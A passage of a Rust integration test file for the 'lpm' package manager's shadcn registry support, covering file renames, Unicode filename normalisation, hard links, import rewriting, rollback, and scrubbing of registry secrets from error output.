    let dry_out = lpm(&project_del)
        .args([
            "add",
            &del_url,
            "--dry-run",
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(dry_out.status.success());
    let dry_json: serde_json::Value = serde_json::from_slice(&dry_out.stdout).unwrap();
    if case_insensitive_del {
        assert!(
            dry_json["stale_files"].as_array().is_none_or(Vec::is_empty),
            "dry-run must not report deleted pre-rename Button.tsx as stale: {dry_json}"
        );
    } else {
        assert_eq!(
            dry_json["stale_files"],
            json!([{"path": "src/components/ui/Button.tsx", "action": "restore"}]),
            "on case-sensitive filesystems, Button.tsx and button.tsx are distinct files: {dry_json}"
        );
    }

    lpm(&project_del)
        .args(["add", &del_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(
        project_del.read_file("src/components/ui/button.tsx"),
        "export const B = 2;\n"
    );
    // Removing must restore the original pre-`--force` user file (at button.tsx
    // on case-insensitive FS after backup migration, or already restored at
    // Button.tsx on case-sensitive FS).
    lpm(&project_del)
        .args(["remove", &del_url])
        .assert()
        .success();
    if case_insensitive_del {
        assert_eq!(
            project_del.read_file("src/components/ui/button.tsx"),
            "export const UserOrig = 1;\n"
        );
    } else {
        assert!(!project_del.file_exists("src/components/ui/button.tsx"));
        assert_eq!(
            project_del.read_file("src/components/ui/Button.tsx"),
            "export const UserOrig = 1;\n"
        );
    }

    // 3. Failed dependency install during case-only rename rolls back BOTH bytes AND filename casing.
    let npm_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/definitely-missing-rollback-dep"))
        .respond_with(ResponseTemplate::new(404))
        .mount(&npm_server)
        .await;
    let project_roll = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_roll, json!({}));
    let roll_url = format!("{}/r/rollcase.json", shadcn_server.uri());
    lpm(&project_roll)
        .args([
            "add",
            &roll_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let fail_out = lpm(&project_roll)
        .args([
            "add",
            &roll_url,
            "--registry",
            &npm_server.uri(),
            "--yes",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!fail_out.status.success());
    assert_eq!(
        project_roll.read_file("src/components/ui/Panel.tsx"),
        "export const Panel = 1;\n"
    );
    let entries: Vec<String> = std::fs::read_dir(project_roll.path().join("src/components/ui"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert!(
        entries.contains(&"Panel.tsx".to_string()),
        "rollback must restore original filename casing 'Panel.tsx', got: {entries:?}"
    );
}

#[tokio::test]
async fn shadcn_preserves_mixed_target_shared_locations_direct_promotion_and_cross_slot_relative_imports()
 {
    let shadcn_server = MockServer::start().await;

    // Shared item with BOTH an implicit `registry:ui` file (`ui/a.tsx`) AND an
    // explicit `target: "@ui/b.tsx"` file (`ui/b.tsx`).
    Mock::given(method("GET"))
        .and(path("/r/mixed-shared.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "mixed-shared",
            "type": "registry:ui",
            "files": [
                { "path": "ui/a.tsx", "type": "registry:ui", "content": "export const A = 1;\n" },
                { "path": "ui/b.tsx", "type": "registry:ui", "target": "@ui/b.tsx", "content": "export const B = 1;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    for parent in ["p1", "p2"] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{parent}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": parent,
                "type": "registry:ui",
                "registryDependencies": ["@t/mixed-shared"],
                "files": [{ "path": format!("ui/{parent}.tsx"), "type": "registry:ui", "content": "export const P = 1;\n" }]
            })))
            .mount(&shadcn_server)
            .await;
    }

    // Cross-slot relative import item: `ui/block.tsx` imports `../lib/utils` and `./sibling`.
    Mock::given(method("GET"))
        .and(path("/r/cross-rel.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "cross-rel",
            "type": "registry:block",
            "files": [
                {
                    "path": "ui/block.tsx",
                    "type": "registry:ui",
                    "content": "import { cn } from \"../lib/utils\";\nimport { Sib } from \"./sibling\";\nexport const Block = () => [cn, Sib];\n"
                },
                {
                    "path": "ui/sibling.tsx",
                    "type": "registry:ui",
                    "content": "export const Sib = 1;\n"
                },
                {
                    "path": "lib/utils.ts",
                    "type": "registry:lib",
                    "content": "export const cn = () => \"\";\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // Deeply nested `tailwind.config` to verify bounded serialization + truncation marker.
    let mut deep_tw = json!("leaf");
    for _ in 0..80 {
        deep_tw = json!([deep_tw, "pad-value-0123456789"]);
    }
    Mock::given(method("GET"))
        .and(path("/r/deep-tw.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "deep-tw",
            "type": "registry:ui",
            "tailwind": { "config": { "theme": { "extend": deep_tw } } },
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );

    // 1. Add p1 with `--path custom-ui`: `a.tsx` goes to `custom-ui/a.tsx`, `b.tsx` goes to `src/components/ui/b.tsx`.
    lpm(&project)
        .args([
            "add",
            "@t/p1",
            "--path",
            "custom-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("custom-ui/a.tsx"));
    assert!(project.file_exists("src/components/ui/b.tsx"));

    // 2. Add p2 with `--path other-ui`: BOTH files of `mixed-shared` must remain at their exact original locations!
    lpm(&project)
        .args([
            "add",
            "@t/p2",
            "--path",
            "other-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("custom-ui/a.tsx"));
    assert!(
        project.file_exists("src/components/ui/b.tsx"),
        "explicit @ui/b.tsx must stay at src/components/ui/b.tsx and not move into custom-ui/b.tsx"
    );
    assert!(!project.file_exists("custom-ui/b.tsx"));

    // 3. Change `[add.paths]` and promote `@t/mixed-shared` directly without `--path`:
    //    existing external dependents (`p1`, `p2`) still require it, so locations stay put!
    project.write_file("lpm.toml", "[add.paths]\nui = \"src/new-ui\"\n");
    lpm(&project)
        .args([
            "add",
            "@t/mixed-shared",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("custom-ui/a.tsx"));
    assert!(project.file_exists("src/components/ui/b.tsx"));
    assert!(!project.file_exists("src/new-ui/a.tsx"));
    assert!(!project.file_exists("src/new-ui/b.tsx"));

    // 4. Cross-slot relative import rewrites `../lib/utils` -> `~/lib/utils` while keeping `./sibling`.
    let project_rel = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_rel, json!({}));
    lpm(&project_rel)
        .args([
            "add",
            &format!("{}/r/cross-rel.json", shadcn_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let block = project_rel.read_file("src/components/ui/block.tsx");
    assert!(
        block.contains(r#"from "~/lib/utils""#),
        "cross-slot ../lib/utils must rewrite to ~/lib/utils, got: {block}"
    );
    assert!(
        block.contains(r#"from "./sibling""#),
        "same-slot ./sibling must stay unchanged, got: {block}"
    );

    // 5. Deeply nested `tailwind.config` stays bounded and marks truncation.
    let tw_out = lpm(&project_rel)
        .args([
            "add",
            &format!("{}/r/deep-tw.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(tw_out.status.success());
    let tw_stderr = String::from_utf8_lossy(&tw_out.stderr);
    assert!(
        tw_stderr.contains("tailwind.config") && tw_stderr.contains("... (truncated)"),
        "expected bounded tailwind.config warning with truncation marker, got: {tw_stderr}"
    );
}

#[tokio::test]
async fn shadcn_locally_renamed_case_alias_hard_links_and_nfc_nfd_renames_behave_safely() {
    let shadcn_server = MockServer::start().await;

    // 1. Locally pre-renamed `foo.tsx` -> `Foo.tsx` before upstream rename (unchanged + --force).
    Mock::given(method("GET"))
        .and(path("/r/prerenamed.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "prerenamed",
            "type": "registry:ui",
            "files": [{ "path": "ui/foo.tsx", "type": "registry:ui", "content": "export const Foo = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/prerenamed.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "prerenamed",
            "type": "registry:ui",
            "files": [{ "path": "ui/Foo.tsx", "type": "registry:ui", "content": "export const Foo = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Cross-directory hard link update (`ui/a.tsx` -> `components/b.tsx`).
    Mock::given(method("GET"))
        .and(path("/r/hardlink.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "hardlink",
            "type": "registry:ui",
            "files": [{ "path": "ui/a.tsx", "type": "registry:ui", "content": "export const V = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/hardlink.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "hardlink",
            "type": "registry:component",
            "files": [{ "path": "components/b.tsx", "type": "registry:component", "content": "export const V = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. Deleted NFC (`caf\u{00e9}.tsx`) overwritten file renamed to NFD (`cafe\u{0301}.tsx`).
    Mock::given(method("GET"))
        .and(path("/r/nfcdel.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "nfcdel",
            "type": "registry:ui",
            "files": [{ "path": "ui/caf\u{00e9}.tsx", "type": "registry:ui", "content": "export const C = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/nfcdel.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "nfcdel",
            "type": "registry:ui",
            "files": [{ "path": "ui/cafe\u{0301}.tsx", "type": "registry:ui", "content": "export const C = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 4. Intra-item NFC + NFD collision must be rejected at planning time.
    Mock::given(method("GET"))
        .and(path("/r/nfc-collide.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "nfc-collide",
            "type": "registry:ui",
            "files": [
                { "path": "ui/caf\u{00e9}.tsx", "type": "registry:ui", "content": "export const A = 1;\n" },
                { "path": "ui/cafe\u{0301}.tsx", "type": "registry:ui", "content": "export const B = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // Case 1: Locally renamed `foo.tsx` -> `Foo.tsx` before upstream rename (both `--yes` and `--force`).
    let run_prerenamed = |use_force: bool| async move {
        let srv = MockServer::start().await;
        Mock::given(method("GET"))
            .and(path("/r/prerenamed.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "prerenamed",
                "type": "registry:ui",
                "files": [{ "path": "ui/foo.tsx", "type": "registry:ui", "content": "export const Foo = 1;\n" }]
            })))
            .up_to_n_times(1)
            .mount(&srv)
            .await;
        Mock::given(method("GET"))
            .and(path("/r/prerenamed.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "prerenamed",
                "type": "registry:ui",
                "files": [{ "path": "ui/Foo.tsx", "type": "registry:ui", "content": "export const Foo = 1;\n" }]
            })))
            .mount(&srv)
            .await;
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(&project, json!({}));
        let url = format!("{}/r/prerenamed.json", srv.uri());
        lpm(&project)
            .args(["add", &url, "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        std::fs::rename(
            project.path().join("src/components/ui/foo.tsx"),
            project.path().join("src/components/ui/Foo.tsx"),
        )
        .unwrap();
        let mut args = vec!["add", &url, "--yes", "--no-install-deps", "--no-skills"];
        if use_force {
            args.push("--force");
        }
        lpm(&project).args(&args).assert().success();
        assert_eq!(
            project.read_file("src/components/ui/Foo.tsx"),
            "export const Foo = 1;\n",
            "locally renamed Foo.tsx must not be deleted (force={use_force})"
        );
        let sources: serde_json::Value =
            serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
        let files = sources["packages"][&url]["files"].as_object().unwrap();
        assert_eq!(files.len(), 1);
        assert!(files.contains_key("src/components/ui/Foo.tsx"));
    };
    run_prerenamed(false).await;
    run_prerenamed(true).await;

    // Case 2: Cross-directory hard link updates `components/b.tsx` cleanly without corrupting `ui/a.tsx`.
    let project_hl = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_hl, json!({}));
    let hl_url = format!("{}/r/hardlink.json", shadcn_server.uri());
    lpm(&project_hl)
        .args(["add", &hl_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    std::fs::hard_link(
        project_hl.path().join("src/components/ui/a.tsx"),
        project_hl.path().join("src/components/b.tsx"),
    )
    .unwrap();
    lpm(&project_hl)
        .args([
            "add",
            &hl_url,
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        project_hl.read_file("src/components/b.tsx"),
        "export const V = 2;\n"
    );
    assert!(
        !project_hl.file_exists("src/components/ui/a.tsx"),
        "old stale hard-link source should be cleaned up cleanly"
    );

    // Case 3: Deleted NFC overwritten file renamed to NFD migrates backup cleanly.
    let project_nfc = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_nfc, json!({}));
    project_nfc.write_file(
        "src/components/ui/caf\u{00e9}.tsx",
        "export const OriginalUser = 1;\n",
    );
    let nfc_url = format!("{}/r/nfcdel.json", shadcn_server.uri());
    lpm(&project_nfc)
        .args([
            "add",
            &nfc_url,
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_file(project_nfc.path().join("src/components/ui/caf\u{00e9}.tsx")).unwrap();
    lpm(&project_nfc)
        .args(["add", &nfc_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    let sources_nfc: serde_json::Value =
        serde_json::from_str(&project_nfc.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        sources_nfc["packages"][&nfc_url]["files"]
            .as_object()
            .unwrap()
            .len(),
        1,
        "NFC->NFD rename must not leave duplicate entries: {sources_nfc}"
    );
    lpm(&project_nfc)
        .args(["remove", &nfc_url])
        .assert()
        .success();
    if cfg!(target_os = "macos") {
        assert_eq!(
            project_nfc.read_file("src/components/ui/cafe\u{0301}.tsx"),
            "export const OriginalUser = 1;\n",
            "removing NFC->NFD migrated overwrite must restore user original"
        );
    } else {
        // On byte-exact filesystems (Linux/Windows), NFC and NFD are distinct
        // filenames: updating restores the overwritten NFC original while
        // creating the NFD file, and removing deletes the NFD file.
        assert!(!project_nfc.file_exists("src/components/ui/cafe\u{0301}.tsx"));
        assert_eq!(
            project_nfc.read_file("src/components/ui/caf\u{00e9}.tsx"),
            "export const OriginalUser = 1;\n",
            "user original NFC file must remain restored after removing NFD item"
        );
    }

    // Case 4: Intra-item NFC + NFD collision is rejected before writing.
    let collide_out = lpm(&project_nfc)
        .args([
            "add",
            &format!("{}/r/nfc-collide.json", shadcn_server.uri()),
            "--yes",
            "--dry-run",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!collide_out.status.success());
    assert!(
        String::from_utf8_lossy(&collide_out.stderr).contains("maps multiple files"),
        "{}",
        String::from_utf8_lossy(&collide_out.stderr)
    );
}

#[tokio::test]
async fn shadcn_per_item_relative_imports_index_disambiguation_shared_promotion_and_selector_guards()
 {
    let shadcn_server = MockServer::start().await;

    // 1. Two items sharing `utils.ts`: alpha (`@lib/alpha-utils.ts`) and beta (`card.tsx` importing `./utils`).
    Mock::given(method("GET"))
        .and(path("/r/alpha.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "alpha",
            "type": "registry:lib",
            "files": [{ "path": "utils.ts", "type": "registry:lib", "target": "@lib/alpha-utils.ts", "content": "export const a = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/beta.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "beta",
            "type": "registry:component",
            "files": [
                { "path": "utils.ts", "type": "registry:component", "content": "export const b = 2;\n" },
                { "path": "card.tsx", "type": "registry:component", "content": "import { b } from \"./utils\";\nexport const Card = () => b;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Explicit `./foo` vs `./foo/index` + bare `..` barrel import across slots.
    Mock::given(method("GET"))
        .and(path("/r/idx-test.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "idx-test",
            "type": "registry:block",
            "files": [
                { "path": "ui/foo.tsx", "type": "registry:ui", "target": "@ui/a/foo.tsx", "content": "export const F = 1;\n" },
                { "path": "ui/foo/index.tsx", "type": "registry:ui", "target": "@ui/b/foo/index.tsx", "content": "export const I = 2;\n" },
                { "path": "ui/bar.tsx", "type": "registry:ui", "content": "import { F } from \"./foo\";\nimport { I } from \"./foo/index\";\nexport const Bar = () => [F, I];\n" },
                { "path": "lib/index.ts", "type": "registry:lib", "content": "export const Root = 3;\n" },
                { "path": "lib/sub/widget.tsx", "type": "registry:ui", "content": "import { Root } from \"..\";\nexport const W = () => Root;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. Shared item with duplicate `file.path` under two distinct targets + edited-copy promotion.
    Mock::given(method("GET"))
        .and(path("/r/dup-src.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dup-src",
            "type": "registry:ui",
            "files": [
                { "path": "ui/a.tsx", "type": "registry:ui", "target": "@ui/one.tsx", "content": "export const One = 1;\n" },
                { "path": "ui/a.tsx", "type": "registry:ui", "target": "@ui/two.tsx", "content": "export const Two = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    for p in ["dp1", "dp2"] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{p}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": p,
                "type": "registry:ui",
                "registryDependencies": ["@t/dup-src"],
                "files": [{ "path": format!("ui/{p}.tsx"), "type": "registry:ui", "content": "export const P = 1;\n" }]
            })))
            .mount(&shadcn_server)
            .await;
    }

    // 4. Shared dependency moved after editing old copy (`aaa/helper.tsx` edited -> `zzz/helper.tsx` active -> promote).
    Mock::given(method("GET"))
        .and(path("/r/helper.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "helper",
            "type": "registry:ui",
            "files": [{ "path": "ui/helper.tsx", "type": "registry:ui", "content": "export const H = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/holder.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "holder",
            "type": "registry:ui",
            "registryDependencies": ["@t/helper"],
            "files": [{ "path": "ui/holder.tsx", "type": "registry:ui", "content": "export const Holder = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 5. Mismatched `?name=button` returning `button-v2` + malformed dep URL echoing `${PRIV_TOK}`.
    Mock::given(method("GET"))
        .and(path("/sel"))
        .and(query_param("name", "button"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button-v2",
            "type": "registry:ui",
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/sec-987654/baddep.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "baddep",
            "type": "registry:ui",
            "registryDependencies": ["https://[bad-host/sec-987654/dep.json"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()),
            "@priv": format!("{}/vault/${{PRIV_TOK}}/{{name}}.json", shadcn_server.uri())
        }),
    );

    // 1. Per-item relative imports: beta keeps `./utils` instead of importing alpha's file.
    lpm(&project)
        .args([
            "add",
            "@t/alpha",
            "@t/beta",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        project
            .read_file("src/components/card.tsx")
            .contains(r#"from "./utils""#),
        "beta's sibling ./utils must not be hijacked by alpha's utils.ts"
    );

    // 2. Explicit `./foo` vs `./foo/index` + bare `..` rewrite cleanly.
    lpm(&project)
        .args([
            "add",
            "@t/idx-test",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let bar = project.read_file("src/components/ui/bar.tsx");
    assert!(bar.contains(r#"from "~/components/ui/a/foo""#), "{bar}");
    assert!(
        bar.contains(r#"from "~/components/ui/b/foo/index""#),
        "{bar}"
    );
    let widget = project.read_file("src/components/ui/lib/sub/widget.tsx");
    assert!(
        widget.contains(r#"from "~/lib/index""#) || widget.contains(r#"from "~/lib""#),
        "bare `..` moved across slots must rewrite to ~/lib or ~/lib/index, got: {widget}"
    );

    // 3. Duplicate `file.path` with two distinct explicit targets succeeds on second parent.
    lpm(&project)
        .args(["add", "@t/dp1", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&project)
        .args(["add", "@t/dp2", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/one.tsx"));
    assert!(project.file_exists("src/components/ui/two.tsx"));

    // 4. Edited old copy `aaa/helper.tsx` + active `zzz/helper.tsx`: direct promotion keeps `zzz/helper.tsx`!
    let project_prom = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project_prom,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&project_prom)
        .args([
            "add",
            "@t/holder",
            "--path",
            "aaa",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    project_prom.write_file("aaa/helper.tsx", "export const Edited = true;\n");
    lpm(&project_prom)
        .args([
            "add",
            "@t/holder",
            "--path",
            "zzz",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project_prom.file_exists("zzz/helper.tsx"));
    lpm(&project_prom)
        .args([
            "add",
            "@t/helper",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        project_prom.file_exists("zzz/helper.tsx"),
        "direct promotion must preserve active zzz/helper.tsx instead of deleting it for retained edited aaa/helper.tsx"
    );

    // 5. Mismatched `?name=button` returning `button-v2` is rejected cleanly.
    let mismatch = lpm(&project)
        .args([
            "add",
            &format!("{}/sel?name=button", shadcn_server.uri()),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!mismatch.status.success());
    assert!(
        String::from_utf8_lossy(&mismatch.stderr).contains("button-v2"),
        "{}",
        String::from_utf8_lossy(&mismatch.stderr)
    );

    // 6. Malformed URL in `registryDependencies` echoing `${PRIV_TOK}` scrubs secret from stderr.
    let port = shadcn_server.address().port();
    let allow_flag = format!("127.0.0.1:{port}:PRIV_TOK");
    let bad_dep = lpm(&project)
        .env("PRIV_TOK", "sec-987654")
        .args([
            "add",
            "@priv/baddep",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!bad_dep.status.success());
    let bad_stderr = String::from_utf8_lossy(&bad_dep.stderr);
    assert!(
        !bad_stderr.contains("sec-987654"),
        "secret leaked in malformed registryDependencies URL error: {bad_stderr}"
    );
}

#[tokio::test]
async fn shadcn_handles_conflicting_remove_selectors_dir_case_reinstall_two_pass_shared_and_dir_barrel_imports()
 {
    let shadcn_server = MockServer::start().await;

    // 1. Conflicting `?name=foo&item=bar` remove + ambiguous batch URLs + secret-echoing item name.
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{ "path": "ui/card.tsx", "type": "registry:ui", "content": "export const Card = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "button"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{ "path": "ui/button.tsx", "type": "registry:ui", "content": "export const Btn = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/sec-echo-777/echo.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "sec-echo-777",
            "type": "registry:ui",
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Directory-case canonicalization (`CustomDir/a.tsx` + `customdir/b.tsx`).
    Mock::given(method("GET"))
        .and(path("/r/dircase.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dircase",
            "type": "registry:ui",
            "files": [
                { "path": "ui/a.tsx", "type": "registry:file", "target": "~/CustomDir/a.tsx", "content": "export const A = 1;\n" },
                { "path": "ui/b.tsx", "type": "registry:file", "target": "~/customdir/b.tsx", "content": "export const B = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. Two-pass shared destination reservation with duplicate `file.path` (prepend + rename without swap).
    Mock::given(method("GET"))
        .and(path("/r/shared-dup.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "shared-dup",
            "type": "registry:ui",
            "files": [
                { "path": "tpl.ts", "type": "registry:file", "target": "~/z/one.ts", "content": "export const ONE = 1;\n" },
                { "path": "tpl.ts", "type": "registry:file", "target": "~/b/two.ts", "content": "export const TWO = 2;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/shared-dup.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "shared-dup",
            "type": "registry:ui",
            "files": [
                { "path": "tpl.ts", "type": "registry:file", "target": "~/z/one-new.ts", "content": "export const ONE_NEW = 11;\n" },
                { "path": "tpl.ts", "type": "registry:file", "target": "~/b/two.ts", "content": "export const TWO = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/shared-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "shared-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/shared-dup"],
            "files": [{ "path": "ui/par.tsx", "type": "registry:ui", "content": "export const Par = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 4. Exact alias `foo.tsx` vs `foo/index.tsx` + multi-level `../..` and `./foo/` preserving `/index`.
    Mock::given(method("GET"))
        .and(path("/r/barrel.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "barrel",
            "type": "registry:block",
            "files": [
                { "path": "index.ts", "type": "registry:lib", "content": "export const RootIdx = 0;\n" },
                { "path": "ui/foo.tsx", "type": "registry:ui", "target": "@ui/group/foo.tsx", "content": "export const FooFile = 1;\n" },
                { "path": "ui/foo/index.tsx", "type": "registry:ui", "target": "@ui/group/foo/index.tsx", "content": "export const FooDir = 2;\n" },
                { "path": "ui/consumer.tsx", "type": "registry:ui", "content": "import { FooFile } from \"@/components/ui/foo\";\nimport { FooDir } from \"@/components/ui/foo/index\";\nimport { FooReg } from \"@/registry/new-york/ui/foo\";\nimport { FooSlash } from \"./foo/\";\nexport const C = () => [FooFile, FooDir, FooReg, FooSlash];\n" },
                { "path": "ui/foo/leaf.tsx", "type": "registry:hook", "content": "import { FooDir } from \".\";\nimport { RootIdx } from \"../..\";\nexport const L = () => [FooDir, RootIdx];\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()),
            "@priv": format!("{}/vault/${{PRIV_TOK}}/{{name}}.json", shadcn_server.uri())
        }),
    );

    // 1a. Conflicting `?name=foo&item=bar` in `lpm remove` must fail and keep `card.tsx`.
    let api_url = format!("{}/api", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &format!("{api_url}?name=card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let bad_rm = lpm(&project)
        .args(["remove", &format!("{api_url}?name=foo&item=bar")])
        .output()
        .unwrap();
    assert!(!bad_rm.status.success());
    assert!(
        project.file_exists("src/components/ui/card.tsx"),
        "conflicting remove selectors must never delete unrelated card.tsx"
    );

    // 1b. Batch with two URLs resolving to same key (`?name=button&theme=light` + `dark`) is rejected.
    let batch_dup = lpm(&project)
        .args([
            "add",
            &format!("{api_url}?name=button&theme=light"),
            &format!("{api_url}?name=button&theme=dark"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!batch_dup.status.success());
    assert!(
        String::from_utf8_lossy(&batch_dup.stderr).contains("same tracked key"),
        "{}",
        String::from_utf8_lossy(&batch_dup.stderr)
    );

    // 1c. Secret-echoing item name is rejected cleanly without leaking secret.
    let port = shadcn_server.address().port();
    let allow_flag = format!("127.0.0.1:{port}:PRIV_TOK");
    let echo_out = lpm(&project)
